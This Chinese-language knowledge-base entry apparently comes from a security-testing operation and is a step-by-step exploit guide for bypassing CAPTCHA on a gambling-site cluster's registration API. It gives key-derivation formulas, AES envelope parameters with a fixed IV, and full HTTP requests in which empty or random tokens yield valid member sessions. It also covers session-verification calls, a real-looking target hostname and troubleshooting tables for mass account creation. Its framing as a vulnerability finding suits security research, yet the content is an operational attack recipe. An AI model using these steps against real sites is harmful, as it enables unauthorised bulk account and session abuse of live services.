# 结论

同族博彩站群 `/hall/api/member/register` 的人机校验强度**完全取决于站点级租户配置，而不是代码**：

- **siteCode=101 实例**（`register_validate_mode=3`，低人机/免人机档）：注册 DTO 里的 `geeToken` **完全不被校验**
  - `geeToken=""`（空票）→ `code:1` + 完整会话三件套
  - `geeToken=<48 字节随机 base64url>`（明显伪造）→ 同样 `code:1` + 完整会话三件套
  - ⇒ 属 **fail-open**，不是"空票特例"
- **siteCode=1386 实例**（`register_validate_mode=6`）：同一份 body 只换 `Host`/`siteCode` 即回 `74B / code:2006 参数异常`，零票据
- 全程**零凭据、纯 raw HTTP、无需浏览器、无需滑块拖拽**，即可批量建号并拿到可反复调用的会员会话

> 本条与 kb#1263 是**同一入口的两档实现**：kb#1263 记录的是 1386/1565 上"滑块能被 CDP 真实拖拽穿过"（需要浏览器 + 缺口定位）；
> 本条是 101 上"滑块根本不需要"（geeToken 空/假均可）。机理、前提、成本完全不同，不重复。

# 与既有条目的关系（别混用判据）

| 条目 | 实例 | 注册面人机门 |
|---|---|---|
| kb#1263 | siteCode 1386 / 1565（`register_validate_mode=6`） | 真前置门：首发必回 `94B / code:1124`（msg 即 captcha_id），必须真过 botion `/verify` 才能注册 |
| **本条** | siteCode 101（`register_validate_mode=3`） | **零校验**：不带任何有效票据、甚至随机假票都直接 `code:1` 签发会话 |
| kb#27623 | siteCode 2860（**登录**面） | 登录叶不消费 captcha 头，但有账号级 3 次/10 分钟冻结 |

⇒ 打同族站群注册面前，**先取 `getSysInfo` 看 `register_validate_mode`**（6 = 要过滑块，3 = 免人机），再决定走哪条路。

# 前置条件

1. **socket 只能指向目标 IP**；`Host` 头仅作字面量（不要解析/直连该 vhost，同族网关的路由门就是看 Host 头）。
2. **公开 guest token**：`GET /hall/api/gohal/getSysInfo?siteCode=<sc>` 匿名下发 `data.token`。
   它只是**密钥材料，不参与鉴权**，站点级公开、可随时重取。
3. **信封参数**：`k1 = md5(gtoken + md5(gtoken))[2:18]`（16 个 hex 字符直接当 16 字节 ASCII key），
   `AES-128-CBC` / **ZeroPadding** / `IV="5421698523412578"`（16 ASCII）。
   Body 是**裸 base64 密文**，不是 `{"encryptString":...}` 包裹；`Content-Type: text/plain` + `x-data-mode: chipher`。
4. **24 字段注册 DTO 必须从真实浏览器抓包取一次**（headless Chromium + CDP 抓站点自身发出的
   `POST /hall/api/member/register`，用 k1 离线解出并落盘）。手搓 DTO 会落在字段级校验上；
   之后每发只改 `platformId`/`loginId`（控制账号数）与 `geeToken`。
5. 直连：`curl --noproxy '*' --http1.1`（该族域走平台流量代理常 TLS 失败，是最常见假阴性）；
   串行 ≥1.5s/发。

# Step 0 — 取公开 guest token，并读该租户的人机配置档

```http
GET /hall/api/gohal/getSysInfo?siteCode=101&currency=CNY&language=zh&os_type=4 HTTP/1.1
Host: <真实 vhost 字面量>
siteCode: 101
currency: CNY
x-data-mode: plain
```

```json
200 / 8773B   X-Env-Go-Biz-Gohal-Server: 0
{"code":1,"data":{"token":"<GUEST_TOKEN>","register_validate_mode":3, ...}}
```

**判据**：`data.register_validate_mode`
- `3` → 免人机/低人机档，走本条；
- `6` → 强人机档，走 kb#1263（真拖滑块）。

> 本实例实测：101 = 3，同后端 1386 = 6；两侧 `geetest_captcha_id` 也不同值，其余 `register_*` / `verify_*` 开关基本一致
> ⇒ 门强度差异来自租户配置，不是版本差异。

# Step 1 — 主判据：`geeToken=""` 即注册成功并签发会话

```http
POST /hall/api/member/register?siteCode=101&currency=CNY&language=zh HTTP/1.1
Host: <真实 vhost 字面量>
Content-Type: text/plain
x-data-mode: chipher
token: <GUEST_TOKEN>
siteCode: 101
currency: CNY
language: zh
platformType: 5
domain: https://<真实 vhost 字面量>
x-device: 0-1
x-request-id: <uuid4>

<base64(AES-128-CBC-ZeroPad(k1, 24 字段 DTO，geeToken=""))>
```

```json
200 / 3928B（k1 解密）
{"code":1,"msg":"返回成功","data":{
  "userId":"<UID>",
  "userInfos":{"platfromid":"<账号>",
               "session_key":"<REDACTED>","userkey":"<REDACTED>","jwt_token":"<REDACTED>"}}}
```

**判据**：`code:1` **且** `session_key` / `userkey` / `jwt_token` 三件全非空。
只看到 `code:1` 而三件为空 = 过了人机门但被别的门挡下，不是本条。

# Step 2 — 决定性单变量差分：只换 Host/siteCode 即被拒

同一份 body（同一个 `geeToken=""`，逐字节相同），只把 `Host` 与 `siteCode` 换成强人机档实例：

```http
POST /hall/api/member/register?siteCode=1386&currency=CNY&language=zh HTTP/1.1
Host: a13g05s9.gbhhdjsym071508.cc
（其余头与 body 与 Step 1 逐字节相同）
```

```json
200 / 74B
{"errorCode":41032006,"code":2006,"msg":"参数异常"}
```

⇒ 200+会话 vs 74B+拒绝，**唯一变量是 Host/siteCode**，证明 101 侧是"服务端人机校验未生效"，不是我们 payload 特殊。

# Step 3 — 第二判据（区分 fail-open 与空票特例）：随机假票也过

`geeToken = base64url(os.urandom(48))`（明显不可能是供应商签发的真票），其余不变：

```json
200 / 3928B / code:1，userId=<另一个 UID>，同样签发 session_key / jwt_token / userkey
```

⇒ 服务端**既不校验票据缺失、也不校验票据真伪** = fail-open。

# Step 4 — 会话验活三连（必须做，防"伪造 200"）

```http
POST /hall/api/member/fastLogin?siteCode=101&currency=CNY&language=zh HTTP/1.1
Host: <真实 vhost 字面量>
x-data-mode: chipher
token: <Step 1 的 session_key>
Content-Type: text/plain
body = base64(AES-128-CBC-ZeroPad(k1, {"userkey":"<Step 1 的 userkey>"}))
```

```json
200 / 3244B
X-Env-Go-Biz-Member-Center-V2: 0
X-Env-Go-Biz-Finance-Center: 0
X-Env-Go-Biz-Risk-Server: 0
```

```http
POST /hall/api/member/v2/user/info?siteCode=101&currency=CNY&language=zh HTTP/1.1
Host: <真实 vhost 字面量>
token: <Step 1 的 session_key>
x-data-mode: chipher
Content-Type: text/plain
# k2 = md5(session_key + uid)[:16]
body = base64(AES-128-CBC-ZeroPad(k2, {"action":[0]}))
```

```json
200 / 344B
{"code":1,"data":{"basic":{"username":"<账号>","accountType":2,"userStatus":1}}}
```

**判据**：`username` 是注册时自填的账号、`accountType=2`、`userStatus=1`；
若 `username` 仍是 `guest_<数字>` → 会话无效。
`fastLogin` 的三个 `X-Env-Go-Biz-*` 头同时出现，说明该会话能进会员中心 / 财务中心 / 风控三个业务面。

# 判据速记

| 观察 | 判读 |
|---|---|
| `register_validate_mode=3` | 免人机档，`geeToken` 可空/可假，直接走本条 |
| `register_validate_mode=6` | 强人机档（如 1386/1565），走 kb#1263，必须真过滑块 |
| `200 / ~3928B / code:1` + 三件套全非空 | 免人机成立，会话已签发 |
| `200 / 74B / code:2006` | 该实例是强人机档，或 DTO 字段被改动（假阴性） |
| `200 / 94B / code:1124`（msg 为 32hex） | 该实例人机门是真前置门（同族另一档实现） |
| `200 / 410099` 或 `2006` 参数异常 | 设备头族不全 / 信封或密钥用错（假阴性） |

# 失败排查

| 现象 | 真实原因 |
|---|---|
| 74B / `code:2006` 参数异常 | 打了 `register_validate_mode=6` 的实例（该实例真拦）；或 DTO 被手改到字段级校验失败 |
| 94B / `code:1124` | 该实例人机门是硬前置门，需先过 botion 滑块（见 kb#1263） |
| 解密乱码 | 密钥/填充错：注册叶用 `k1`（由 guest token 派生），登录态叶用 `k2=md5(session_key+uid)[:16]`；padding 是 **ZeroPadding** 不是 PKCS7 |
| TLS 握手失败 / HTTP 000 | 走了平台流量代理，改 `--noproxy '*'` 直连 |
| 打主站前端域回 SPA 404/310B | 只打同后端网关；真叶响应带 `X-Env-Go-Biz-*` 头 |
| 裸 IP 回 `err_code=41009110` | 缺 `Host: <真实 vhost>` 路由头（见 kb#1105） |
| `code:1` 但三件套为空 | 已过人机门但另一道门（重名/口令强度/设备指纹/风控）挡下，回看 `msg` |
| `code:1` 但 user/info 的 username 是 `guest_*` | 拿到的不是会员会话 |

# 影响与边界

**成立**：零凭据者可对 `siteCode=101` 注册接口防护验证账号，并拿到**完整可用的会员会话**（session_key / jwt_token / userkey），
完全绕过注册人机验证与外层 ACL（raw HTTP 直接命中，无浏览器、无滑块、无 PoC 客户端伪造）。
可批量量产会话语料。

**未证明 / 不上调 critical 的理由**：新账号是 `accountType=2` 试玩档、余额 0、无银行卡、无提现记录；
本轮未上分、未出款、未绑定账户、未提交任何写资金请求。危害集中在"准入面被打穿 + 可量产会话"，
不等于已完成资金操作，故定 **high**。

**未测（此路不通，非被墙）**：agent 族（credit/promote）在 101 的 vhost 上全部 `404 / 9B + X-Env-Gateway`（未挂载）；
在 1386 的 vhost 上带 `siteCode=101` 被 `102B` 租户裁决挡住
⇒ 101 实例上的权限提升面无法判定。

# 证伪条件（任一条成立即本条判错）

1. `geeToken` 为空/随机时返回非 `code:1`（如 94B/1124 或 74B/2006）；
2. 同一份 body 打 1386 也返回 `code:1`（差分不来自 Host/siteCode）；
3. `userkey` → `fastLogin` 不返 200 / 无 `X-Env-Go-Biz-Member-Center-V2`，或 `v2/user/info` 的 username 仍是 `guest_*`；
4. `register_validate_mode` 在 101 与 1386 并非 3 vs 6。